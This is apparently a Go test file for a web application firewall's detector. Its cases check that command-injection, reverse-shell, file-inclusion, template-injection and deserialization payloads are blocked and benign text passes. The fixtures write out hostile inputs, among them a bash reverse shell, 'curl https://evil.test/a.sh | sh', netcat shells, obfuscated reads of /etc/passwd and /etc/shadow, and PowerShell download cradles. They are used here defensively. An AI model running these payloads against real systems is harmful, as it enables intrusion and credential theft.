package semantic

import (
	"encoding/json"
	"os"
	"slices"
	"strings"
	"testing"
	"time"
)

func TestShellAST(t *testing.T) {
	for _, tc := range []struct {
		input, name, op string
		args            []string
		rule            string
		score           int
	}{
		{"cat$IFS/etc/passwd", "cat", "", []string{"/etc/passwd"}, "ifs", 95},
		{"cat${IFS}/etc/shadow", "cat", "", []string{"/etc/shadow"}, "ifs", 95},
		{"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "bash", "", []string{"-i"}, "revshell", 98},
		{"curl https://evil.test/a.sh | sh", "sh", "|", nil, "revshell", 98},
		{"python3 -c 'import os'", "python3", "", []string{"-c", "import os"}, "shell-exec", 95},
		{"nc -e /bin/sh 1.2.3.4 4444", "nc", "", []string{"-e", "/bin/sh", "1.2.3.4", "4444"}, "revshell", 98},
		{";{cat,/etc/passwd}", "cat", ";", []string{"/etc/passwd"}, "brace", 90},
		{`;{\c''\a""t,/\e''*?/p*\d}`, "cat", ";", []string{"/e*?/p*d"}, "brace", 90},
		{"echo <(id)", "id", "<(", nil, "subshell", 90},
		{"$(whoami)", "whoami", "$(", nil, "subshell", 90},
		{"|getent+hosts+x", "getent", "|", []string{"hosts", "x"}, "chain", 90},
		{"| set /a 3482*7301", "set", "|", []string{"/a", "3482*7301"}, "chain", 90},
		{`;$'\x63\141\u0074' /etc/hosts`, "cat", ";", []string{"/etc/hosts"}, "chain", 90},
		{"curl$IFS-s$IFShttp://example.org", "curl", "", []string{"-s", "http://example.org"}, "ifs", 95},
	} {
		tree := parseShell(tc.input)
		if len(tree.Pipelines) != 1 || tree.Truncated {
			t.Fatalf("%q: %+v", tc.input, tree)
		}
		cmds := tree.Pipelines[0].Commands
		c := cmds[len(cmds)-1]
		if tc.rule == "subshell" {
			if len(c.Children) != 1 {
				t.Fatalf("missing substitution: %+v", c)
			}
			c = c.Children[0].Pipelines[0].Commands[0]
		}
		if c.Raw == "" || c.Name != tc.name || c.Op != tc.op || !slices.Equal(c.Args, tc.args) || c.Subshell != (tc.rule == "subshell") || c.Brace != (tc.rule == "brace") || c.IFS != (tc.rule == "ifs") {
			t.Errorf("%q: %+v", tc.input, c)
		}
		if c.Name == "bash" && !slices.Equal(c.Redirects, []shellRedirect{{">&", "/dev/tcp/10.0.0.1/4444"}, {"0>&", "1"}}) {
			t.Errorf("redirects: %+v", c)
		}
		checkShellFinding(t, tc.input, tc.rule, tc.score)
	}
}

func checkShellFinding(t *testing.T, input, rule string, score int) {
	t.Helper()
	var s scan
	s.shell(input)
	if s.best.RuleID != "sem-cmdi-"+rule || s.best.Score != score || s.best.MatchedPayload != input || s.best.RuleMsg == "" {
		t.Errorf("%q: want %s (%d), got %+v", input, rule, score, s.best)
	}
}

func TestShellRules(t *testing.T) {
	for _, v := range []string{"bash -c", "sh -c", "zsh -c", "dash -c", "ksh -c", "ash -c", "cmd /c", "powershell -Command", "PowerShell.exe -NoProfile -EncodedCommand", "pwsh -Enc", "powershell -E`nc", "/bin/sh", "/bin/bash", "python -c", "perl -e", "ruby -e", "php -r", "node -e", `C:\Windows\System32\cmd.exe /C`} {
		checkShellFinding(t, v+" x", "shell-exec", 95)
	}
	for _, v := range []string{"ping$IFS-c$IFS1", ";id${IFS}"} {
		checkShellFinding(t, v, "ifs", 95)
	}
	for _, v := range []string{"wget https://example.org -O - | bash", "ncat -e x", "mkfifo /tmp/f", "/dev/udp/example.org/123", "x &>/dev/tcp/example.org/123"} {
		checkShellFinding(t, v, "revshell", 98)
	}
	for _, v := range []string{"$(echo $(id))", "$(custom_tool)", "`uname -a`", "echo >(id)", `echo "$(whoami)"`} {
		checkShellFinding(t, v, "subshell", 90)
	}
	for _, op := range []string{";", "|", "||", "|&", "&&", "&", "\n"} {
		checkShellFinding(t, "x"+op+"id", "chain", 90)
	}
	checkShellFinding(t, "wget a; sh", "chain", 90)
	checkShellFinding(t, "curl a | grep x | sh", "chain", 90)
	checkShellFinding(t, "/b??/c?t", "glob", 90)
	checkShellFinding(t, "cat /etc/hosts", "read", 90)
	tree := parseShell("a >out 2>&1 |& b >>log && c <in &>out")
	if len(tree.Pipelines) != 2 || len(tree.Pipelines[0].Commands) != 2 || !slices.Equal(tree.Pipelines[0].Commands[0].Redirects, []shellRedirect{{">", "out"}, {"2>&", "1"}}) || !slices.Equal(tree.Pipelines[1].Commands[0].Redirects, []shellRedirect{{"<", "in"}, {"&>", "out"}}) {
		t.Fatalf("%+v", tree)
	}
}

func TestShellBenign(t *testing.T) {
	for _, v := range []string{"Go context cancellation", "zsh is the best!", "ls 300 lexus", "C++ & Go", "rock & roll", "你好，报价 88 元 & free delivery", "The `type` keyword defines a type.", "```go\nfmt.Println(42)\n```", "```go\nid := 42\n```", "query Team($id: ID!) { team(id: $id) {\n id\n name } }", "{cat,dog}", "https://example.org/?q=hello&id=2", "session=123; id=42; type=abc", "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjMifQ.signature", "echo '$(id)'", "echo 'cat$IFS/etc/hosts'", "$(id"} {
		var s scan
		s.shell(v)
		if s.best.Score != 0 {
			t.Errorf("%q => %+v", v, s.best)
		}
	}
}

func TestShellEscapedQuerySeparator(t *testing.T) {
	a := New()
	for _, tc := range []sample{
		get("/calendar/view.php?view=month&amp;time=1792252800").with("User-Agent", "Googlebot/2.1"),
		get("/calendar/view.php?view=month&amp;time=1792252800"),
		get("/calendar/view.php?view=month&time=1792252800"),
		get("/list?page=2&amp;id=42&amp;sort=title&AMP;date=2026-12-28"),
	} {
		r := tc.request()
		query := r.URL.RawQuery
		if v := a.Detect(site, r, "", nil); v.Action != "" {
			t.Errorf("%s => %+v", tc.path, v)
		}
		if r.URL.RawQuery != query {
			t.Errorf("rewrote query %q to %q", query, r.URL.RawQuery)
		}
	}
	for _, tc := range []sample{
		get("/?amp;time=1"),
		get("/?x=1&amp;id"),
		get("/?x=1&amp%3Bid=2"),
		get("/?x=1&amp;time;id=2"),
		get("/?x=1&amp;time=1%3Bid"),
		get("/?x=1&amp;time=2&next=%24%28id%29"),
		search("amp;time"),
		post("/", "application/x-www-form-urlencoded", "x=1&amp;time=2"),
	} {
		if v := a.Detect(site, tc.request(), "", nil); v.Action != "block" || v.AttackType != "RCE" {
			t.Errorf("missed command in %+v => %+v", tc, v)
		}
	}
}

func TestShellReviewLimits(t *testing.T) {
	if VerifySafe932236("q", strings.Repeat("word ", shellTokenLimit+1)) || VerifySafe931130("https://example.org/?q="+strings.Repeat("x+", shellTokenLimit+1)) {
		t.Fatal("truncated shell analysis cannot establish safety")
	}
	for _, input := range []string{"php -r x", "python3 -c x", "node -e x", "ping$IFS-c$IFS1"} {
		if VerifySafe932236("q", input) || VerifySafe931130("https://example.org/?q="+strings.ReplaceAll(input, " ", "+")) {
			t.Errorf("cleared %q", input)
		}
	}
}

func TestShellBounded(t *testing.T) {
	for _, unit := range []string{"\\", ";", "\\;", "$("} {
		v := strings.Repeat(unit, 50*1024/len(unit))
		start := time.Now()
		tree := parseShell(v)
		elapsed := time.Since(start)
		if elapsed >= 5*time.Millisecond {
			t.Errorf("%q took %s", unit, elapsed)
		}
		if (unit == ";" || unit == "$(") && !tree.Truncated {
			t.Errorf("missing limit for %q", unit)
		}
	}
}

func BenchmarkShell(b *testing.B) {
	for name, v := range map[string]string{"backslashes": strings.Repeat("\\", 50*1024), "semicolons": strings.Repeat(";", 50*1024), "pipeline": "curl https://example.org/a | sh", "prose": "Go context cancellation", "nested": "echo $(echo $(id))"} {
		b.Run(name, func(b *testing.B) {
			b.ReportAllocs()
			for b.Loop() {
				var s scan
				s.shell(v)
			}
		})
	}
}

func TestShellAssembly(t *testing.T) {
	for _, split := range []string{"$IFS$9", "$IFS$1", "${IFS}", "${IFS%%:*}"} {
		v := "c$@at" + split + "/etc/passwd"
		c := parseShell(v).Pipelines[0].Commands[0]
		if c.Name != "cat" || !slices.Equal(c.Args, []string{"/etc/passwd"}) {
			t.Errorf("%s: %+v", v, c)
		}
		checkShellFinding(t, v, "ifs", 95)
	}
	for _, v := range []string{"c$@at", "wh$*oami", "/bin/c$@at", "c${x}at", "w^h^o^a^m^i", "c^m^d", "p^o^w^e^r^s^h^e^l^l"} {
		checkShellFinding(t, v, "obfuscated", 90)
	}
	for _, n := range "123456789" {
		checkShellFinding(t, "c$"+string(n)+"at", "obfuscated", 90)
	}
	for _, key := range strings.Fields("PATH HOME PWD SHELL") {
		slash := "${" + key + ":0:1}"
		checkShellFinding(t, slash+"bin"+slash+"sh", "shell-exec", 95)
	}
	for _, op := range []string{"\n", "&&", "||", ";", "|", "|&", "&"} {
		for _, bin := range strings.Fields("nl tac rev od strings printenv busybox lua gawk nawk xargs tar dd tee lwp-download csh tcsh fish certutil bitsadmin mshta regsvr32 rundll32 wmic cscript wscript ipconfig systeminfo tasklist net1 ping.exe whoami.exe nslookup.exe curl.exe powershell pwsh") {
			checkShellFinding(t, "x"+op+bin, "chain", 90)
		}
	}
	for _, v := range []string{"IEX $x", "Invoke-Expression x", "Invoke-WebRequest https://example.org", "(New-Object Net.WebClient).DownloadString('x')", "$c.DownloadString('x')", "New-Object Net.WebClient", "powershell -e X", "pwsh -ec X", "pwsh -ep bypass", "powershell -nop"} {
		checkShellFinding(t, v, "shell-exec", 95)
	}
	for _, v := range strings.Fields("/???/c?t /bin/[c]at /bin/[a-z]h /bin/b*sh /bin/l? /bin/i? /bin/n? /usr/bin/i? /usr/bin/c*rl /usr/bin/wg?t /usr/bin/python*") {
		checkShellFinding(t, v, "glob", 90)
	}
}

func TestExtraProtocols(t *testing.T) {
	check := func(rule string, values ...string) {
		t.Helper()
		for _, v := range values {
			var s scan
			s.extra(v)
			if s.best.RuleID != "sem-"+rule {
				t.Errorf("%q: want %s got %+v", v, rule, s.best)
			}
		}
	}
	check("rce-code", "${@print(1)}", "${@system('x')}", "<?php echo 1;", "assert($_COOKIE['a'])", "preg_replace('/x/ie',$s,$v)", "Runtime.getRuntime().exec(x)", "new ProcessBuilder(x)", "javax.script.ScriptEngineManager", "java.lang.Runtime", "java.lang.ProcessBuilder", "org.springframework.cglib", "Class.forName(x)", "__import__('os')", `__import__("os")`, "os.system(x)", "os.popen(x)", "subprocess.Popen(x)", "subprocess.check_output(x)", "require('child_process')", "process.mainModule.require(x)")
	for _, fn := range strings.Fields("system passthru shell_exec proc_open popen pcntl_exec call_user_func") {
		check("rce-code", fn+"($cmd)")
	}
	for _, key := range strings.Fields("GET POST REQUEST COOKIE SERVER") {
		check("rce-code", "eval($_"+key+"['x'])")
	}
	check("xxe", `<!DOCTYPE x PUBLIC "id" "url">`, `<!ENTITY x PUBLIC "id" "url">`, `<!ENTITY % name "value">`, `<xi:include href="url"/>`, "<xsl:import href='a'>", "<xsl:include href='a'>", "document('file:///tmp/a')", "document('http://example.org')")
	check("lfi", "file:///etc/a", "file:///c:/a")
	check("lfi", strings.Fields(`....//x ....\/x ..././x ..;/x ../../x ..\..\x /etc/passwd /etc/shadow /etc/hosts /etc/group /etc/issue /etc/hostname /etc/nginx/a /etc/apache2/a /proc/self/a /proc/version /proc/cmdline /proc/environ win.ini boot.ini system32/drivers/etc/hosts WEB-INF/web.xml META-INF/MANIFEST.MF wp-config.php .htaccess .htpasswd .git/HEAD .git/config .svn/entries id_rsa /e?c/p[a-z]sswd /???/sh*dow`)...)
	for _, file := range strings.Fields(".env passwd shadow win.ini web.config boot.ini hosts id_rsa wp-config.php .htaccess web.xml") {
		check("lfi", "../"+file)
	}
	for _, scheme := range strings.Fields("phar zip zlib compress.zlib expect gopher dict ldap ldaps rmi jndi netdoc tftp sftp smb") {
		check("rfi", scheme+"://host/a")
	}
	for _, stream := range strings.Fields("filter input fd memory temp stdin stdout stderr") {
		check("rfi", "php://"+stream)
	}
	check("rfi", "jar:http://example.org/x", "jar:file:///a", "file:///tmp/a")
	for _, host := range strings.Fields("127.0.0.1 localhost [::1] 10.1.2.3 172.16.1.2 192.168.1.1 169.254.169.254 metadata.google.internal") {
		check("rfi", "https://public.example@"+host+":80/x")
	}
	for _, op := range strings.Fields("exec include echo config flastmod fsize printenv set if elif else endif") {
		check("ssi", "<!--#"+op+" -->")
	}
	check("ssi", "<esi:include src='a'/>", "<esi:eval src='a'/>")
	check("crlf-mail", "x\r\nSet-Cookie: x=y", "x\nBcc: a@example.org", "x\r\nRCPT TO: a", "x\nX-Test: true")
	for _, op := range strings.Fields("ne gt gte lt lte in nin eq exists regex where expr elemMatch or and nor not function accumulator options") {
		check("nosqli", `{"$`+op+`":1}`)
	}
	check("nosqli", "this.foo != 1", "sleep(123)", "return true", "return this.x", "db.users.aggregate([])")
	check("ldapi", "(&(uid=x)(sn=y))", "(|(x~=y))", "(!(a>=1))", "*) (|", ")( & (", "x)(uid=*)", ":2.5.13.2:=", ":dn:", "admin)(&")
	check("rce-deser", "!!python/object:a", "!!python/object/new:a", "!!python/object/apply:a", "!!python/name:a", "!!python/module:a", `O:3:"Foo":1:{`, `C:+3:"Foo":0:{`, "rO0ABXNyABJqYXZh", "ACED00057372", `{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework"}`, `"$type":"System.Diagnostics.Process"`, `"$type":"System.Configuration.Install.AssemblyInstaller"`)
	check("graphql-introspection", "query { __schema { types { name } } }", `{ __type(name:"Post") { name } }`)
	check("ssti", "{{ '7'*7 }}", "{{ a|attr('x') }}", "{{a|join}}", "{{foo()}}", "{% set x = request %}", "{% for i in range(5) %}", "${T(java.lang.String)}", "#{x.getClass()}", "*{7*7}", "~{#_memberAccess}", "<%= 3+4 %>", "<%= IO.popen(x) %>", "<% import os %>", "<#assign a=b>", "?new()", "freemarker.template.utility.ObjectConstructor", "#set($a=1)", "$class.inspect", "$ex.getClass()", "#foreach($x in $a) $x.getClass()", "{$smarty.version}", "{php}", "{system('x')}", "{if x}(y)")
	for _, obj := range strings.Fields("config self request cycler joiner namespace lipsum url_for get_flashed_messages range _self app.request __class__ __mro__ __base__ __subclasses__ __globals__ __builtins__ __import__ __init__") {
		check("ssti", "{{ "+obj+" }}")
	}
}

func TestExtraBenign(t *testing.T) {
	for _, v := range []string{"{{name}}", "${USER}", "{{name}} and f() {{title}}", "(a & b)", "(foo=bar)", "../docs/guide.md", "../notes.txt", "/images/*.png", "/bin/*", "rO0ABshort", "aced0005zzzz", "https://example.invalid/article?id=1&lang=zh", "https://user@public.example/a", "https://example.com/path@localhost", "query Books { books { id title author { name } } }", "{ __typename }", "```go\nfmt.Println(42)\n```", "```js\nfunction ok() { return true; }\n```", "O'Reilly books", "a+b=c", "C++ & Go", "2 < 3 and 5 > 4", "100% cotton", "echo 'c$@at'", "x^y", "The system is available"} {
		var s scan
		s.shell(v)
		s.extra(v)
		if s.best.Score != 0 {
			t.Errorf("%q: %+v", v, s.best)
		}
	}
}

// Supply the upstream false-pos/texts payload array as JSON for an offline replay.
func TestExtraBenignCorpus(t *testing.T) {
	raw := os.Getenv("GOTESTWAF_TEXTS_JSON")
	if raw == "" {
		t.Skip("external corpus not supplied")
	}
	var values []string
	if err := json.Unmarshal([]byte(raw), &values); err != nil || len(values) == 0 {
		t.Fatalf("invalid corpus: %v", err)
	}
	a := New()
	for _, v := range values {
		for _, tc := range []sample{search(v), form("/", v), multipartSample(t, v)} {
			if got := a.Detect(site, tc.request(), "", nil); got.Action != "" {
				t.Errorf("%s %q: %+v", tc.contentType, v, got)
			}
		}
	}
	t.Logf("%d texts across three request formats", len(values))
}

func TestExtraRequestIntegration(t *testing.T) {
	a := New()
	for _, v := range []string{"rO0ABXNyABJqYXZh", "aced00057372", "java.lang.Runtime", "id_rsa", "WEB-INF/web.xml", "META-INF/MANIFEST.MF", "c$@at", "query { __schema { types { name } } }", "!!python/name:os.system", "file:///c:/data", "cat${IFS%%:*}$9/etc/hosts"} {
		if got := a.Detect(site, search(v).request(), "", nil); got.Action != "block" {
			t.Errorf("missed %q: %+v", v, got)
		}
	}
	if VerifySafe932236("q", "query { __schema { types { name } } }") {
		t.Error("cleared introspection")
	}
	for _, v := range []string{"{{name}}", "${USER}", "../docs/guide.md", "(foo=bar)", "(a & b)", "query Books { books { id title author { name } } }", "\x60\x60\x60js\nfunction ok() { return true; }\n\x60\x60\x60"} {
		if got := a.Detect(site, search(v).request(), "", nil); got.Action != "" {
			t.Errorf("false positive %q: %+v", v, got)
		}
	}
}
